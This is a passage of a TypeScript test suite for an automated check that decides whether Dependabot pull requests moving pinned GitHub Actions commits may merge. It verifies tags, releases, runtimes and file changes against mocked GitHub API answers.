      '.': { devDependencies: { typescript: locked(`~${version}`, version) } },
    });
    serve({
      'tools/package.json': [
        JSON.stringify(manifest),
        JSON.stringify({ ...manifest, devDependencies: { typescript: '~5.9.3' } }),
      ],
      'tools/pnpm-lock.yaml': [
        lockDocument(['typescript@5.9.2'], importer('5.9.2')),
        lockDocument(['typescript@5.9.3'], importer('5.9.3')),
      ],
    });
    await assertMerges('"typescript" 5.9.2 → 5.9.3 (patch)');
  });

  test('leaves a subfolder package.json checked against the root lockfile to the person', async () => {
    const manifest = { name: 'tool', devDependencies: { typescript: '~5.9.2' } };
    serve({
      'tools/package.json': [
        JSON.stringify(manifest),
        JSON.stringify({ ...manifest, devDependencies: { typescript: '~5.9.3' } }),
      ],
      'pnpm-lock.yaml': [lockDocument(['typescript@5.9.2']), lockDocument(['typescript@5.9.3'])],
    });
    await assertLeft(/for the importer "tools"/);
  });
});

// The Actions rule: a pull request that moves the pins of a listed action in action.yml files. The
// commits and the release of actions/setup-node are GitHub's own: v7.0.0 and v7.2.0, both tags on
// their commit, the second commit behind main, a node24 action, and an immutable release.
const SETUP_NODE = 'actions/setup-node';
const V700 = '820762786026740c76f36085b0efc47a31fe5020';
const V720 = '8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce';
// The repository ids of the list, as GitHub answers them.
const LISTED: [string, number][] = [
  ['actions/checkout', 197814629],
  [SETUP_NODE, 189476904],
  ['actions/upload-artifact', 192625955],
  ['actions/download-artifact', 192626254],
  ['actions/github-script', 205262760],
];
const MINUTE = 60_000;
// An action file of honeyglass/actions' own form: a composite action whose first step a pin names.
const actionText = (pin: string) =>
  [
    'name: example',
    'description: Sets up Node and runs a step.',
    '',
    'runs:',
    '  using: composite',
    '  steps:',
    '    # Pinned to a commit, not to a tag.',
    `    - uses: ${pin}`,
    '      with:',
    '        node-version: 24',
    '    - shell: bash',
    '      run: echo done',
    '',
  ].join('\n');
const pinOf = (name: string, sha: string, version: string) => `${name}@${sha} # v${version}`;
// An action file whose steps each pin one of the pins, in order.
const pinnedSteps = (pins: string[]) =>
  actionText(pins[0] ?? '').replace(
    '    - shell: bash\n',
    [...pins.slice(1).map(pin => `    - uses: ${pin}\n`), '    - shell: bash\n'].join(''),
  );
const OLD_PIN = pinOf(SETUP_NODE, V700, '7.0.0');
const NEW_PIN = pinOf(SETUP_NODE, V720, '7.2.0');
// A commit id of a version no fixture of GitHub's names, the same for every run.
const shaOf = (seed: string) => createHash('sha1').update(seed).digest('hex');
// The requests GitHub answers of an action's repository.
const repositoryKey = (name: string) => `GET /repos/${name}`;
const refKey = (name: string, version: string) => `GET /repos/${name}/git/ref/tags/v${version}`;
const compareKey = (name: string, sha: string) => `GET /repos/${name}/compare/main...${sha}`;
const metadataKey = (name: string, sha: string) =>
  `GET /repos/${name}/contents/action.yml?ref=${sha}`;
const releaseKey = (name: string, version: string) =>
  `GET /repos/${name}/releases/tags/v${version}`;
const metadataOf = (using: string) =>
  `name: setup\nruns:\n  using: ${using}\n  main: dist/index.js\n`;
const releaseOf = (version: string, publishedAt = Date.now() - 15 * DAY_MS - 60 * MINUTE) => ({
  tag_name: `v${version}`,
  draft: false,
  prerelease: false,
  immutable: true,
  published_at: new Date(publishedAt).toISOString(),
  created_at: '2026-11-11T10:00:00Z',
});
// GitHub's answers for an action's repository: its id and name, a lightweight tag on its commit for
// each version, and for each new version its commit behind main, a node24 action.yml there, and an
// immutable release published 15 days and an hour ago.
const serveAction = (
  name: string,
  id: number,
  tags: Record<string, string>,
  versions: string[],
) => {
  answers.set(repositoryKey(name), {
    status: 200,
    body: { id, full_name: name, default_branch: 'main', private: false },
  });
  for (const [version, sha] of Object.entries(tags))
    answers.set(refKey(name, version), {
      status: 200,
      body: { ref: `refs/tags/v${version}`, object: { type: 'commit', sha } },
    });
  for (const version of versions) {
    const sha = tags[version] ?? '';
    answers.set(compareKey(name, sha), { status: 200, body: { status: 'behind', ahead_by: 0 } });
    answers.set(metadataKey(name, sha), { status: 200, raw: metadataOf('node24') });
    answers.set(releaseKey(name, version), { status: 200, body: releaseOf(version) });
  }
};
// The pull request of honeyglass/actions that moves actions/setup-node from 7.0.0 to 7.2.0 in an
// action.yml, with GitHub's answers for it.
const servePins = (
  files: Record<string, [string, string]> = {
    'dependabot-auto-merge/check/action.yml': [actionText(OLD_PIN), actionText(NEW_PIN)],
  },
) => {
  serve(files);
  serveAction(SETUP_NODE, 189476904, { '7.0.0': V700, '7.2.0': V720 }, ['7.2.0']);
};
const SETUP_NODE_MOVE =
  '"actions/setup-node" 7.0.0 → 7.2.0 (minor, 8fccf15, immutable release, 15 days public)';
// The check, asserted to fail with the refusal's kind and a reason, and to write no merge line.
const assertRefused = async (kind: string, reason: RegExp) => {
  answers.set(COMMITS, { status: 200, body: [commit()] });
  const result = await check();
  assert.equal(result.status, 2, result.stdout);
  assert.equal(result.output, '');
  assert.deepEqual(refusalOf(result.stderr), { kind, step: STEP });
  assert.match(result.stderr, reason);
  return result;
};
// Whether the check asked GitHub about a repository other than the pull request's.
const isActionRead = ({ key }: Request) => key.startsWith('GET /repos/actions/');

describe('check, the Actions rule', () => {
  test("merges a move of a listed action's pin in an action.yml once GitHub's facts hold", async () => {
    servePins();
    await assertMerges(SETUP_NODE_MOVE);
    assert.deepEqual(
      requests.filter(isActionRead).map(({ key, authorization }) => [key, authorization]),
      [
        repositoryKey(SETUP_NODE),
        refKey(SETUP_NODE, '7.0.0'),
        refKey(SETUP_NODE, '7.2.0'),
        compareKey(SETUP_NODE, V720),
        metadataKey(SETUP_NODE, V720),
        releaseKey(SETUP_NODE, '7.2.0'),
      ].map(key => [key, 'Bearer test-token']),
    );
    assert.deepEqual(registryRequests, []);
  });

  test('merges one move that three action.yml files in three folders make, named once', async () => {
    const both: [string, string] = [actionText(OLD_PIN), actionText(NEW_PIN)];
    servePins({
      'claude/plugin-validate/action.yml': both,
      'dependabot-auto-merge/check/action.yml': both,
      'dependabot-auto-merge/find-reruns/action.yml': both,
    });
    await assertMerges(SETUP_NODE_MOVE);
    assert.equal(requests.filter(isActionRead).length, 6);
  });

  test('merges two pins at two versions that move to one version, each a move', async () => {
    const V710 = shaOf('7.1.0');
    servePins({
      'action.yml': [
        pinnedSteps([OLD_PIN, pinOf(SETUP_NODE, V710, '7.1.0')]),
        pinnedSteps([NEW_PIN, NEW_PIN]),
      ],
    });
    serveAction(SETUP_NODE, 189476904, { '7.0.0': V700, '7.1.0': V710, '7.2.0': V720 }, ['7.2.0']);
    await assertMerges(
      `${SETUP_NODE_MOVE}, "actions/setup-node" 7.1.0 → 7.2.0 (minor, 8fccf15, immutable release, 15 days public)`,
    );
  });

  test('merges a pin of each action on the list', async () => {
    for (const [name, id] of LISTED) {
      const [from, to] = [shaOf(`${name}@7.1.0`), shaOf(`${name}@7.1.1`)];
      serve({
        'action.yml': [
          actionText(pinOf(name, from, '7.1.0')),
          actionText(pinOf(name, to, '7.1.1')),
        ],
      });
      serveAction(name, id, { '7.1.0': from, '7.1.1': to }, ['7.1.1']);
      await assertMerges(
        `"${name}" 7.1.0 → 7.1.1 (patch, ${to.slice(0, 7)}, immutable release, 15 days public)`,
      );
    }
  });

  test("merges an annotated tag that names the pin's commit", async () => {
    servePins();
    const tagObject = shaOf('annotated v7.2.0');
    answers.set(refKey(SETUP_NODE, '7.2.0'), {
      status: 200,
      body: { ref: 'refs/tags/v7.2.0', object: { type: 'tag', sha: tagObject } },
    });
    answers.set(`GET /repos/${SETUP_NODE}/git/tags/${tagObject}`, {
      status: 200,
      body: { tag: 'v7.2.0', sha: tagObject, object: { type: 'commit', sha: V720 } },
    });
    await assertMerges(SETUP_NODE_MOVE);
  });

  test('merges a commit identical with the default branch, and a node20 action', async () => {
    servePins();
    answers.set(compareKey(SETUP_NODE, V720), { status: 200, body: { status: 'identical' } });
    answers.set(metadataKey(SETUP_NODE, V720), { status: 200, raw: metadataOf("'node20'") });
    await assertMerges(SETUP_NODE_MOVE);
  });

  test('merges a modified action.yaml', async () => {
    servePins({ 'tools/action.yaml': [actionText(OLD_PIN), actionText(NEW_PIN)] });
    await assertMerges(SETUP_NODE_MOVE);
  });

  // A pin of the action in a folder below the repository reads that folder's action.yml alone.
  const SUB = `${SETUP_NODE}/sub`;
  const SUB_METADATA = `GET /repos/${SETUP_NODE}/contents/sub/action.yml?ref=${V720}`;
  const subPins = () => {
    servePins({
      'action.yml': [actionText(pinOf(SUB, V700, '7.0.0')), actionText(pinOf(SUB, V720, '7.2.0'))],
    });
    answers.delete(metadataKey(SETUP_NODE, V720));
  };

  test('merges a pin of a folder below the repository by the action.yml of that folder', async () => {
    subPins();
    answers.set(SUB_METADATA, { status: 200, raw: metadataOf('node24') });
    await assertMerges(SETUP_NODE_MOVE.replace(`"${SETUP_NODE}"`, `"${SUB}"`));
    assert.ok(requests.some(({ key }) => key === SUB_METADATA));
  });

  test("leaves a pin of a folder whose action.yml is composite to the person, though the root's is node24", async () => {
    subPins();
    answers.set(SUB_METADATA, { status: 200, raw: metadataOf('composite') });
    answers.set(metadataKey(SETUP_NODE, V720), { status: 200, raw: metadataOf('node24') });
    await assertLeft(
      /: its sub\/action.yml at 8fccf15 runs "composite", and only a JavaScript action/,
    );
  });

  // One version of a repository names one commit: two commits for it wait before any read of GitHub.
  const OTHER = shaOf('another commit of v7.2.0');
  const twice: [string, Record<string, [string, string]>, RegExp][] = [
    [
      'two lines of one file',
      {
        'action.yml': [
          pinnedSteps([OLD_PIN, OLD_PIN]),
          pinnedSteps([NEW_PIN, pinOf(SETUP_NODE, OTHER, '7.2.0')]),
        ],
      },
      /"actions\/setup-node@7\.2\.0" is pinned at two commits, 8fccf15 and [0-9a-f]{7}, and one version names one commit/,
    ],
    [
      'two files',
      {
        'one/action.yml': [actionText(OLD_PIN), actionText(NEW_PIN)],
        'two/action.yml': [actionText(OLD_PIN), actionText(pinOf(SETUP_NODE, OTHER, '7.2.0'))],
      },
      /"actions\/setup-node@7\.2\.0" is pinned at two commits/,
    ],
    [
      'two folders of one repository',
      {
        'one/action.yml': [actionText(OLD_PIN), actionText(NEW_PIN)],
        'two/action.yml': [
          actionText(pinOf(SUB, V700, '7.0.0')),
          actionText(pinOf(SUB, OTHER, '7.2.0')),
        ],
      },
      /"actions\/setup-node@7\.2\.0" is pinned at two commits/,
    ],
    [
      'an old and a new pin of one version',
      {
        'one/action.yml': [actionText(OLD_PIN), actionText(NEW_PIN)],
        'two/action.yml': [
          actionText(pinOf(SETUP_NODE, OTHER, '7.2.0')),
          actionText(pinOf(SETUP_NODE, shaOf('7.2.1'), '7.2.1')),
        ],
      },
      /"actions\/setup-node@7\.2\.0" is pinned at two commits/,
    ],
  ];
  for (const [name, pins, reason] of twice)
    test(`leaves one version at two commits in ${name} to the person, and asks GitHub about no action`, async () => {
      servePins(pins);
      await assertLeft(reason);
      assert.equal(requests.some(isActionRead), false);
    });

  // The changed files: action files alone, each modified, outside the workflows' folder.
  const files: [string, () => void, RegExp][] = [
    [
      'a package.json beside an action.yml',
      () =>
        servePins({
          'action.yml': [actionText(OLD_PIN), actionText(NEW_PIN)],
          'package.json': ['{}', '{}'],
        }),
      /"package.json" is "modified", and a pull request with an action file merges only with modified action.yml or action.yaml files outside \.github\/workflows\//,
    ],
    [
      'an added action.yml',
      () => {
        servePins();
        answers.set(FILES, {
          status: 200,
          body: [{ filename: 'new/action.yml', status: 'added' }],
        });
      },
      /"new\/action.yml" is "added", and a pull request with an action file merges only/,
    ],
    [
      'a workflow in a folder below the workflows',
      () => serve({ '.github/workflows/sub/x.yml': [actionText(OLD_PIN), actionText(NEW_PIN)] }),
      /"\.github\/workflows\/sub\/x.yml" is "modified", and only a modified package.json or pnpm-lock.yaml merges\n/,
    ],
    [
      'a workflow named action.yml, which GitHub runs as a workflow',
      () => serve({ '.github/workflows/action.yml': [actionText(OLD_PIN), actionText(NEW_PIN)] }),
      /"\.github\/workflows\/action.yml" is a workflow file, which waits for the person/,
    ],
    [
      'a workflow beside an action.yml',
      () =>
        servePins({
          'action.yml': [actionText(OLD_PIN), actionText(NEW_PIN)],
          '.github/workflows/ci.yml': [actionText(OLD_PIN), actionText(NEW_PIN)],
        }),
      /"\.github\/workflows\/ci.yml" is a workflow file, which waits for the person: the merge app holds no Workflows permission/,
    ],
  ];
  for (const [name, arrange, reason] of files)
    test(`leaves ${name} to the person, and asks GitHub about no action`, async () => {
      arrange();
      await assertLeft(reason);
      assert.equal(requests.some(isActionRead), false);
    });

  // A change of an action file beyond its pins, in its text or its documents.
  const changed = (old: string, now: string) => () => servePins({ 'action.yml': [old, now] });
  const texts: [string, () => void, RegExp][] = [
    [
      'a changed with: line',
      changed(
        actionText(OLD_PIN),
        actionText(NEW_PIN).replace('node-version: 24', 'node-version: 22'),
      ),
      /line 10 of "action.yml" is no pin of the form/,
    ],
    [
      'a changed comment',
      changed(actionText(OLD_PIN), actionText(NEW_PIN).replace('not to a tag', 'not to a branch')),
      /line 7 of "action.yml" is no pin of the form/,
    ],
    [
      'a new line',
      changed(actionText(OLD_PIN), `${actionText(NEW_PIN)}# more\n`),
      /"action.yml" holds 14 lines, and 13 at the parent, and only a pin may change/,
    ],
    [
      'a CR at the end of the pin line',
      changed(actionText(OLD_PIN), actionText(`${NEW_PIN}\r`)),
      /line 8 of "action.yml" is no pin of the form/,
    ],
    [
      'a pin without its comment',
      changed(actionText(`${SETUP_NODE}@${V700}`), actionText(`${SETUP_NODE}@${V720}`)),
      /line 8 of "action.yml" is no pin of the form/,
    ],
    [
      'a comment of the major version alone',
      changed(actionText(`${SETUP_NODE}@${V700} # v7`), actionText(`${SETUP_NODE}@${V720} # v7`)),
      /line 8 of "action.yml" is no pin of the form/,
    ],
    [
      'a comment whose version moves without the commit',
      changed(actionText(OLD_PIN), actionText(pinOf(SETUP_NODE, V700, '7.2.0'))),
      /line 8 of "action.yml" changes the version of its comment alone/,
    ],
    [
      'another action on the line',
      changed(actionText(OLD_PIN), actionText(pinOf('actions/checkout', V720, '7.2.0'))),
      /line 8 of "action.yml" changes more than the commit and the version it pins/,
    ],
    [
      'another path below the repository on the line',
      changed(actionText(OLD_PIN), actionText(pinOf(`${SETUP_NODE}/sub`, V720, '7.2.0'))),
      /line 8 of "action.yml" changes more than the commit and the version it pins/,
    ],
  ];
  for (const [name, arrange, reason] of texts)
    test(`leaves ${name} to the person`, async () => {
      arrange();
      await assertLeft(reason);
      assert.equal(requests.some(isActionRead), false);
    });

  // The pin form at a place that is no step's uses: the documents differ, or the steps do not.
  const inScript = (pin: string) =>
    actionText(OLD_PIN).replace('      run: echo done', `      run: |\n        uses: ${pin}`);
  // A step whose uses is a block scalar holding a pin line as its text.
  const asBlock = (pin: string) =>
    actionText(OLD_PIN).replace(
      `    - uses: ${OLD_PIN}\n`,
      `    - uses: |-\n        uses: ${pin}\n`,
    );
  // A pinned step, then a step whose uses is such a block scalar.
  const beside = (pin: string, blockPin: string) =>
    actionText(pin).replace(
      '    - shell: bash\n',
      `    - uses: |-\n        uses: ${blockPin}\n    - shell: bash\n`,
    );
  const asDefault = (pin: string) =>
    actionText(OLD_PIN).replace(
      'runs:\n',
      `inputs:\n  node:\n    default: |\n      uses: ${pin}\n\nruns:\n`,
    );
  const documents: [string, () => void, RegExp][] = [
    [
      "a pin line inside a step's run script",
      changed(inScript(OLD_PIN), inScript(NEW_PIN)),
      /"action.yml" changes more than the uses of the steps at runs\.steps/,
    ],
    [
      "a line of the pin form as an input's default",
      changed(asDefault(OLD_PIN), asDefault(NEW_PIN)),
      /"action.yml" changes more than the uses of the steps at runs\.steps/,
    ],
    [
      "a block scalar as a step's uses, whose text is a pin line",
      changed(asBlock(OLD_PIN), asBlock(NEW_PIN)),
      /"action.yml" changes a pin line that is no step's uses at runs\.steps/,
    ],
    [
      "a pin beside a block scalar as a step's uses, both lines moved",
      changed(beside(OLD_PIN, pinOf(SETUP_NODE, V700, '7.0.0')), beside(NEW_PIN, NEW_PIN)),
      /"action.yml" changes a pin line that is no step's uses at runs\.steps/,
    ],
    [
      'an anchor',
      changed(
        actionText(OLD_PIN).replace('node-version: 24', 'node-version: &node 24'),
        actionText(NEW_PIN).replace('node-version: 24', 'node-version: &node 24'),
      ),
      /"action.yml" at the parent: YAML with an anchor, which the check does not read in an action file\n/,
    ],
    [
      'an explicit tag, by which the runner may read a value otherwise',
      changed(
        actionText(OLD_PIN).replace('node-version: 24', 'node-version: !!str 24'),
        actionText(NEW_PIN).replace('node-version: 24', 'node-version: !!str 24'),
      ),
      /"action.yml" at the parent: YAML with an explicit tag, which the check does not read in an action file\n/,
    ],
    [
      'two documents',
      changed(`${actionText(OLD_PIN)}---\nname: two\n`, `${actionText(NEW_PIN)}---\nname: two\n`),
      /"action.yml" at the parent: 2 YAML documents, and an action file holds one/,
    ],
    [
      'a document nested past the stack',
      changed(
        `${actionText(OLD_PIN)}deep: ${'['.repeat(20000)}${']'.repeat(20000)}\n`,
        `${actionText(NEW_PIN)}deep: ${'['.repeat(20000)}${']'.repeat(20000)}\n`,
      ),
      /"action.yml" at the parent: YAML with an error \(RESOURCE_EXHAUSTION at line 13,/,
    ],
  ];
  for (const [name, arrange, reason] of documents)
    test(`leaves ${name} to the person`, async () => {
      arrange();
      await assertLeft(reason);
      assert.equal(requests.some(isActionRead), false);
    });

  // The list and the move, judged before GitHub is asked.
  const moves: [string, [string, string], [string, string], string, RegExp][] = [
    [
      'an action the list does not name',
      [V700, '3.3.0'],
      [V720, '3.4.0'],
      'actions/create-github-app-token',
      /"actions\/create-github-app-token" is an action of "actions\/create-github-app-token", which the check's list of actions does not name/,
    ],
    [
      'a listed name under another owner',
      [V700, '7.0.0'],
      [V720, '7.2.0'],
      'someone/setup-node',
      /"someone\/setup-node" is an action of "someone\/setup-node", which the check's list/,
    ],
    [
      'a listed name in other letters',
      [V700, '7.0.0'],
      [V720, '7.2.0'],
      'Actions/Setup-Node',
      /"Actions\/Setup-Node" is an action of "Actions\/Setup-Node", which the check's list/,
    ],
    [
      'a major version',
      [V700, '7.2.0'],
      [V720, '8.0.0'],
      SETUP_NODE,
      /"actions\/setup-node" 7\.2\.0 → 8\.0\.0 is "version-update:semver-major", and only minor and patch versions merge/,
    ],
    [
      'a 0.x minor',
      [V700, '0.3.1'],
      [V720, '0.4.0'],
      SETUP_NODE,
      /"actions\/setup-node" 0\.3\.1 → 0\.4\.0 is "version-update:semver-major"/,
    ],
    [
      'a move down',
      [V700, '7.2.0'],
      [V720, '7.1.0'],
      SETUP_NODE,
      /"actions\/setup-node" 7\.2\.0 → 7\.1\.0 moves down/,
    ],
    [
      'the same version at another commit',
      [V700, '7.2.0'],
      [V720, '7.2.0'],
      SETUP_NODE,
      /"actions\/setup-node" 7\.2\.0 moves to another commit at the same version/,
    ],
  ];
  for (const [name, [fromSha, fromVersion], [toSha, toVersion], action, reason] of moves)
    test(`leaves ${name} to the person, and asks GitHub about no action`, async () => {
      servePins({
        'action.yml': [
          actionText(pinOf(action, fromSha, fromVersion)),
          actionText(pinOf(action, toSha, toVersion)),
        ],
      });
      await assertLeft(reason);
      assert.equal(
        requests.some(
          ({ key }) =>
            key.startsWith('GET /repos/') && !key.startsWith(`GET /repos/${REPOSITORY}/`),
        ),
        false,
      );
    });

  // GitHub's facts, each in its order: the repository, the tags, the default branch, the runtime,
  // the release.
  const tagObject = shaOf('annotated v7.2.0');
  const facts: [string, () => void, RegExp][] = [
    [
      'a repository of another id',
      () =>
        answers.set(repositoryKey(SETUP_NODE), {
          status: 200,
          body: { id: 1, full_name: SETUP_NODE, default_branch: 'main' },
        }),
      /GitHub names the repository "actions\/setup-node" with the id 1, and the check's list "actions\/setup-node" with the id 189476904/,
    ],
    [
      'a repository of another name, as a renamed one answers',
      () =>
        answers.set(repositoryKey(SETUP_NODE), {
          status: 200,
          body: { id: 189476904, full_name: 'actions/setup-node-renamed', default_branch: 'main' },
        }),
      /GitHub names the repository "actions\/setup-node-renamed" with the id 189476904/,
    ],
    [
      'a new tag on another commit',
      () =>
        answers.set(refKey(SETUP_NODE, '7.2.0'), {
          status: 200,
          body: { ref: 'refs/tags/v7.2.0', object: { type: 'commit', sha: shaOf('moved') } },
        }),
      /: the tag v7\.2\.0 names [0-9a-f]{7}, not the pinned 8fccf15/,
    ],
    [
      'no new tag',
      () => answers.delete(refKey(SETUP_NODE, '7.2.0')),
      /: GitHub holds no tag v7\.2\.0/,
    ],
    [
      'an old tag on another commit',
      () =>
        answers.set(refKey(SETUP_NODE, '7.0.0'), {
          status: 200,
          body: { ref: 'refs/tags/v7.0.0', object: { type: 'commit', sha: shaOf('moved') } },
        }),
      /: the tag v7\.0\.0 names [0-9a-f]{7}, not the pinned 8207627/,
    ],
    [
      'a tag that names a tag',
      () => {
        answers.set(refKey(SETUP_NODE, '7.2.0'), {
          status: 200,
          body: { ref: 'refs/tags/v7.2.0', object: { type: 'tag', sha: tagObject } },
        });
        answers.set(`GET /repos/${SETUP_NODE}/git/tags/${tagObject}`, {
          status: 200,
          body: { object: { type: 'tag', sha: shaOf('inner') } },
        });
      },
      /: the tag v7\.2\.0 names a tag, not a commit/,
    ],
    [
      'a commit ahead of the default branch',
      () => answers.set(compareKey(SETUP_NODE, V720), { status: 200, body: { status: 'ahead' } }),
      /: 8fccf15 lies on no default branch of actions\/setup-node, as GitHub's compare answers "ahead"/,
    ],
    [
      'a commit that diverged from the default branch',
      () =>
        answers.set(compareKey(SETUP_NODE, V720), { status: 200, body: { status: 'diverged' } }),
      /as GitHub's compare answers "diverged"/,
    ],
    [
      'a commit GitHub does not know',
      () => answers.delete(compareKey(SETUP_NODE, V720)),
      /: 8fccf15 lies on no default branch of actions\/setup-node, as GitHub's compare knows no such commit/,
    ],
    [
      'a composite action',
      () =>
        answers.set(metadataKey(SETUP_NODE, V720), { status: 200, raw: metadataOf('composite') }),
      /: its action.yml at 8fccf15 runs "composite", and only a JavaScript action, node20 or node24, merges/,
    ],
    [
      'a Docker action',
      () => answers.set(metadataKey(SETUP_NODE, V720), { status: 200, raw: metadataOf('docker') }),
      /runs "docker", and only a JavaScript action/,
    ],
    [
      'a using the list does not name yet',
      () => answers.set(metadataKey(SETUP_NODE, V720), { status: 200, raw: metadataOf('node26') }),
      /runs "node26", and only a JavaScript action/,
    ],
    [
      'no action.yml at the commit',
      () => answers.delete(metadataKey(SETUP_NODE, V720)),
      /: actions\/setup-node holds no action.yml at 8fccf15/,
    ],
    [
      'a release GitHub does not hold immutable',
      () =>
        answers.set(releaseKey(SETUP_NODE, '7.2.0'), {
          status: 200,
          body: { ...releaseOf('7.2.0'), immutable: false },
        }),
      /: GitHub does not hold the release v7\.2\.0 immutable, so its tag can move/,
    ],
    [
      'no release',
      () => answers.delete(releaseKey(SETUP_NODE, '7.2.0')),
      /: GitHub holds no release v7\.2\.0/,
    ],
    [
      'a draft',
      () =>
        answers.set(releaseKey(SETUP_NODE, '7.2.0'), {
          status: 200,
          body: { ...releaseOf('7.2.0'), draft: true, published_at: null },
        }),
      /: the release v7\.2\.0 is a draft/,
    ],
    [
      'a prerelease',
      () =>
        answers.set(releaseKey(SETUP_NODE, '7.2.0'), {
          status: 200,
          body: { ...releaseOf('7.2.0'), prerelease: true },
        }),
      /: the release v7\.2\.0 is a prerelease/,
    ],
    [
      'a release of another tag',
      () =>
        answers.set(releaseKey(SETUP_NODE, '7.2.0'), {
          status: 200,
          body: { ...releaseOf('7.2.0'), tag_name: 'v7.2.0-rc.1' },
        }),
      /: the release v7\.2\.0 names the tag "v7\.2\.0-rc\.1"/,
    ],
    [
      'a release public for 13 days',
      () =>
        answers.set(releaseKey(SETUP_NODE, '7.2.0'), {
          status: 200,
          body: releaseOf('7.2.0', Date.now() - 13 * DAY_MS - 60 * MINUTE),
        }),
      /: the immutable release v7\.2\.0, public for 13 days; it merges from 14 days on, with a later pull request/,
    ],
  ];
  for (const [name, arrange, reason] of facts)
    test(`leaves a pin of ${name} to the person`, async () => {
      servePins();
      arrange();
      await assertLeft(
        new RegExp(
          `^no merge, left to the person: "actions/setup-node" 7\\.0\\.0 → 7\\.2\\.0[\\s\\S]*${reason.source}`,
        ),
      );
    });

  // An answer of GitHub the check cannot read, or that GitHub would not give: no verdict. An answer
  // GitHub's schema refuses is kind bug, as for every other read of GitHub.
  const unread: [string, () => void, string, RegExp][] = [
    [
      'a repository GitHub does not know',
      () => answers.delete(repositoryKey(SETUP_NODE)),
      'ask',
      /GitHub answered 404 to GET [^ ]+\/repos\/actions\/setup-node/,
    ],
    [
      "a used-up rate limit on the repository's read",
      () =>
        answers.set(repositoryKey(SETUP_NODE), {
          status: 403,
          body: { message: 'API rate limit exceeded' },
          headers: { 'x-ratelimit-remaining': '0', 'x-ratelimit-reset': '1797000000' },
        }),
      'retry',
      /as its limit of requests is used up/,
    ],
    [
      'a failure of GitHub on the release',
      () =>
        answers.set(releaseKey(SETUP_NODE, '7.2.0'), {
          status: 500,
          body: { message: 'Server Error' },
        }),
      'retry',
      /GitHub answered 500 to GET [^ ]+\/releases\/tags\/v7\.2\.0/,
    ],
    [
      'a redirect of the repository',
      () =>
        answers.set(repositoryKey(SETUP_NODE), {
          status: 301,
          location: '/repositories/189476904',
          body: { message: 'Moved Permanently' },
        }),
      'ask',
      /GitHub answered 301 to GET [^ ]+\/repos\/actions\/setup-node, a redirect to "\/repositories\/189476904" that the program does not follow with the token[\s\S]*ask the person whether the repository was renamed or transferred, and to name it by its current name/,
    ],
    [
      'a release without its immutable field',
      () => {
        const { immutable: _, ...release } = releaseOf('7.2.0');
        answers.set(releaseKey(SETUP_NODE, '7.2.0'), { status: 200, body: release });
      },
      'bug',
      /releases\/tags\/v7\.2\.0: the JSON does not match its schema at immutable/,
    ],
    [
      'a compare of a status the check does not know',
      () => answers.set(compareKey(SETUP_NODE, V720), { status: 200, body: { status: 'unknown' } }),
      'bug',
      /compare\/main\.\.\.8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce: the JSON does not match its schema at status/,
    ],
    [
      'a reference of another name',
      () =>
        answers.set(refKey(SETUP_NODE, '7.2.0'), {
          status: 200,
          body: { ref: 'refs/tags/v7.2.0-rc.1', object: { type: 'commit', sha: V720 } },
        }),
      'ask',
      /git\/ref\/tags\/v7\.2\.0 answered the reference "refs\/tags\/v7\.2\.0-rc\.1"/,
    ],
    [
      'an action.yml with an anchor',
      () =>
        answers.set(metadataKey(SETUP_NODE, V720), {
          status: 200,
          raw: 'runs:\n  using: &using node24\n  main: dist/index.js\n',
        }),
      'ask',
      /contents\/action.yml\?ref=8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce: YAML with an anchor, which the check does not read in an action file/,
    ],
    [
      'an action.yml of two documents',
      () =>
        answers.set(metadataKey(SETUP_NODE, V720), {
          status: 200,
          raw: `${metadataOf('node24')}---\n${metadataOf('composite')}`,
        }),
      'ask',
      /: 2 YAML documents, and an action file holds one/,
    ],
  ];
  for (const [name, arrange, kind, reason] of unread)
    test(`refuses ${name}, and merges nothing`, async () => {
      servePins();
      arrange();
      await assertRefused(kind, reason);
    });

  // Five moves of ten versions, each pin at the commit its tag names: the most the check reads.
  const FIVE = [0, 1, 2, 3, 4];
  const versionPin = (version: string) => pinOf(SETUP_NODE, shaOf(version), version);
  const olds = FIVE.map(at => versionPin(`7.0.${at}`));
  const news = FIVE.map(at => versionPin(`7.1.${at}`));

  test('reads ten pairs of an action and a version, and merges', async () => {
    servePins({ 'action.yml': [pinnedSteps(olds), pinnedSteps(news)] });
    const versions = FIVE.flatMap(at => [`7.0.${at}`, `7.1.${at}`]);
    const tags = Object.fromEntries(versions.map(version => [version, shaOf(version)]));
    serveAction(
      SETUP_NODE,
      189476904,
      tags,
      versions.filter(version => version.startsWith('7.1.')),
    );
    answers.set(COMMITS, { status: 200, body: [commit()] });
    answers.set(RULES, { status: 200, body: REQUIRED_CHECKS });
    const result = await check();
    assert.equal(result.output, 'merge=true\n', result.stdout + result.stderr);
    assert.equal(requests.filter(isActionRead).length, 1 + 10 + 5 * 3);
  });

  // The most requests a pull request the check reads can cost: ten versions of one action in a
  // chain of nine moves, each tag annotated, so one repository, two reads a tag, and a compare, an
  // action.yml and a release for each of the nine new versions.
  test('reads at most 48 requests of GitHub, for ten versions in a chain of annotated tags', async () => {
    const chain = Array.from({ length: 10 }, (_, at) => `7.0.${at}`);
    servePins({
      'action.yml': [
        pinnedSteps(chain.slice(0, 9).map(versionPin)),
        pinnedSteps(chain.slice(1).map(versionPin)),
      ],
    });
    serveAction(
      SETUP_NODE,
      189476904,
      Object.fromEntries(chain.map(version => [version, shaOf(version)])),
      chain.slice(1),
    );
    for (const version of chain) {
      const tagObject = shaOf(`tag ${version}`);
      answers.set(refKey(SETUP_NODE, version), {
        status: 200,
        body: { ref: `refs/tags/v${version}`, object: { type: 'tag', sha: tagObject } },
      });
      answers.set(`GET /repos/${SETUP_NODE}/git/tags/${tagObject}`, {
        status: 200,
        body: { object: { type: 'commit', sha: shaOf(version) } },
      });
    }
    answers.set(COMMITS, { status: 200, body: [commit()] });
    answers.set(RULES, { status: 200, body: REQUIRED_CHECKS });
    const result = await check();
    assert.equal(result.output, 'merge=true\n', result.stdout + result.stderr);
    assert.equal(requests.filter(isActionRead).length, 48);
  });

  test('refuses eleven pairs of an action and a version before any read of GitHub', async () => {
    const before = pinnedSteps([...olds, versionPin('7.0.4')]);
    const after = pinnedSteps([...news, versionPin('7.1.5')]);
    servePins({ 'action.yml': [before, after] });
    await assertRefused(
      'ask',
      /moves more actions and versions than the check reads: 11 pairs of an action and a version, and it reads at most 10/,
    );
    assert.equal(requests.some(isActionRead), false);
  });

  test('sends no request to an action of a pull request that waits in the first pass', async () => {
    servePins({
